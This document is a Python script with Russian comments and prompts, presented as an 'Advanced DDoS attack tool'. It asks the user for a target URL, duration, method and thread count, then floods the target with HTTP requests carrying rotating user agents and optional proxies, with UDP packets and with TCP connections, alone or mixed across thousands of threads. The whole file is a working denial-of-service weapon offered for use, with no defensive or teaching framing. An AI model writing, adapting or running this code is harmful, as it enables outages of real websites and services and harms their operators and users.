#!/usr/bin/env python3
import requests
import threading
import time
import random
import socket
import os
import sys
from urllib.parse import urlparse
from concurrent.futures import ThreadPoolExecutor

class AdvancedDDoS:
    def __init__(self, target, threads=1000, duration=300, method='http'):
        self.target = target
        self.threads = threads
        self.duration = duration  # в секундах (5 минут = 300 секунд)
        self.method = method.lower()
        self.start_time = time.time()
        self.user_agents = self.load_user_agents()
        self.proxies = self.load_proxies()
        
        # Парсинг URL для получения хоста и порта
        parsed_url = urlparse(target)
        self.host = parsed_url.hostname
        self.port = parsed_url.port or 80 if parsed_url.scheme == 'http' else 443
        
        # Генерация случайных IP-адресов для маскировки
        self.fake_ips = self.generate_fake_ips(1000)
        
    def load_user_agents(self):
        """Загрузка списка User-Agent для маскировки"""
        user_agents = [
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36",
            "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/14.0.3 Safari/605.1.15",
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:89.0) Gecko/20100101 Firefox/89.0",
            "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.114 Safari/537.36",
            "Mozilla/5.0 (iPhone; CPU iPhone OS 14_6 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/14.0 Mobile/15E148 Safari/604.1",
            "Mozilla/5.0 (iPad; CPU OS 14_6 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/14.0 Mobile/15E148 Safari/604.1",
            "Mozilla/5.0 (Linux; Android 10; SM-G975F) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.120 Mobile Safari/537.36",
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36 Edg/91.0.864.64",
            "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36",
            "Mozilla/5.0 (X11; CrOS x86_64 14092.77.0) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.164 Safari/537.36"
        ]
        return user_agents
    
    def load_proxies(self):
        """Загрузка списка прокси-серверов"""
        proxies = []
        try:
            with open('proxies.txt', 'r') as f:
                for line in f:
                    proxies.append(line.strip())
        except:
            pass
        return proxies if proxies else None
    
    def generate_fake_ips(self, count):
        """Генерация случайных IP-адресов"""
        fake_ips = []
        for _ in range(count):
            fake_ips.append(f"{random.randint(1, 254)}.{random.randint(1, 254)}.{random.randint(1, 254)}.{random.randint(1, 254)}")
        return fake_ips
    
    def get_random_user_agent(self):
        """Получение случайного User-Agent"""
        return random.choice(self.user_agents)
    
    def get_random_proxy(self):
        """Получение случайного прокси"""
        if self.proxies:
            return random.choice(self.proxies)
        return None
    
    def http_flood(self):
        """HTTP flood атака"""
        while time.time() - self.start_time < self.duration:
            try:
                headers = {
                    'User-Agent': self.get_random_user_agent(),
                    'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8',
                    'Accept-Language': 'en-US,en;q=0.5',
                    'Accept-Encoding': 'gzip, deflate',
                    'Connection': 'keep-alive',
                    'Cache-Control': 'max-age=0',
                    'Referer': self.target
                }
                
                proxy = self.get_random_proxy()
                proxies_dict = None
                if proxy:
                    proxies_dict = {
                        'http': proxy,
                        'https': proxy
                    }
                
                response = requests.get(
                    self.target,
                    headers=headers,
                    proxies=proxies_dict,
                    timeout=5,
                    allow_redirects=True
                )
                
                print(f"Атака HTTP: {response.status_code} - {self.target}")
                
            except Exception as e:
                print(f"Ошибка HTTP атаки: {str(e)}")
    
    def udp_flood(self):
        """UDP flood атака"""
        while time.time() - self.start_time < self.duration:
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                bytes_to_send = random._urandom(1024)
                
                while time.time() - self.start_time < self.duration:
                    fake_ip = random.choice(self.fake_ips)
                    sock.sendto(bytes_to_send, (self.host, self.port))
                    print(f"UDP атака на {self.host}:{self.port} с IP {fake_ip}")
                    
            except Exception as e:
                print(f"Ошибка UDP атаки: {str(e)}")
    
    def tcp_flood(self):
        """TCP flood атака"""
        while time.time() - self.start_time < self.duration:
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.connect((self.host, self.port))
                
                # Отправка случайных данных
                random_data = random._urandom(1024)
                sock.send(random_data)
                print(f"TCP атака на {self.host}:{self.port}")
                
                sock.close()
                
            except Exception as e:
                print(f"Ошибка TCP атаки: {str(e)}")
    
    def mixed_attack(self):
        """Смешанная атака с использованием всех методов"""
        attack_methods = [self.http_flood, self.udp_flood, self.tcp_flood]
        
        with ThreadPoolExecutor(max_workers=self.threads) as executor:
            for _ in range(self.threads):
                method = random.choice(attack_methods)
                executor.submit(method)
    
    def run(self):
        """Запуск атаки"""
        print(f"Начало атаки на {self.target}")
        print(f"Метод: {self.method}")
        print(f"Количество потоков: {self.threads}")
        print(f"Длительность: {self.duration} секунд")
        print("-" * 50)
        
        if self.method == 'http':
            self.http_flood()
        elif self.method == 'udp':
            self.udp_flood()
        elif self.method == 'tcp':
            self.tcp_flood()
        elif self.method == 'mixed':
            self.mixed_attack()
        else:
            print("Неверный метод атаки. Используйте: http, udp, tcp, mixed")
        
        print("\nАтака завершена!")

def main():
    # Интерактивный ввод данных
    print("=" * 50)
    print("     ADVANCED DDoS ATTACK TOOL")
    print("=" * 50)
    
    # Ввод цели
    while True:
        target = input("Введите URL цели (например, http://example.com): ").strip()
        if target:
            # Проверка формата URL
            if not (target.startswith('http://') or target.startswith('https://')):
                target = 'http://' + target
            break
        print("Ошибка: URL не может быть пустым!")
    
    # Ввод длительности в минутах
    while True:
        try:
            duration_minutes = int(input("Введите длительность атаки в минутах: ").strip())
            if duration_minutes > 0:
                duration_seconds = duration_minutes * 60
                break
            print("Ошибка: Длительность должна быть больше 0!")
        except ValueError:
            print("Ошибка: Введите число!")
    
    # Ввод метода атаки
    while True:
        method = input("Выберите метод атаки (http/udp/tcp/mixed, по умолчанию mixed): ").strip().lower()
        if method in ['http', 'udp', 'tcp', 'mixed', '']:
            if method == '':
                method = 'mixed'
            break
        print("Ошибка: Используйте http, udp, tcp или mixed!")
    
    # Ввод количества потоков
    while True:
        try:
            threads = int(input("Введите количество потоков (рекомендуется 1000-5000, по умолчанию 1000): ").strip())
            if threads > 0:
                break
            print("Ошибка: Количество потоков должно быть больше 0!")
        except ValueError:
            threads = 1000
            break
    
    # Проверка прав суперпользователя
    if os.geteuid() != 0:
        print("\nВНИМАНИЕ: Для запуска этого скрипта требуются права суперпользователя (sudo)")
        print("Пожалуйста, перезапустите скрипт с правами root")
        sys.exit(1)
    
    # Создание и запуск атаки
    print("\n" + "=" * 50)
    print("         АТАКА НАЧАЛАСЬ!")
    print("=" * 50)
    print(f"Цель: {target}")
    print(f"Длительность: {duration_minutes} минут")
    print(f"Метод: {method}")
    print(f"Количество потоков: {threads}")
    print("=" * 50)
    
    ddos = AdvancedDDoS(
        target=target,
        threads=threads,
        duration=duration_seconds,
        method=method
    )
    ddos.run()

if __name__ == "__main__":
    main()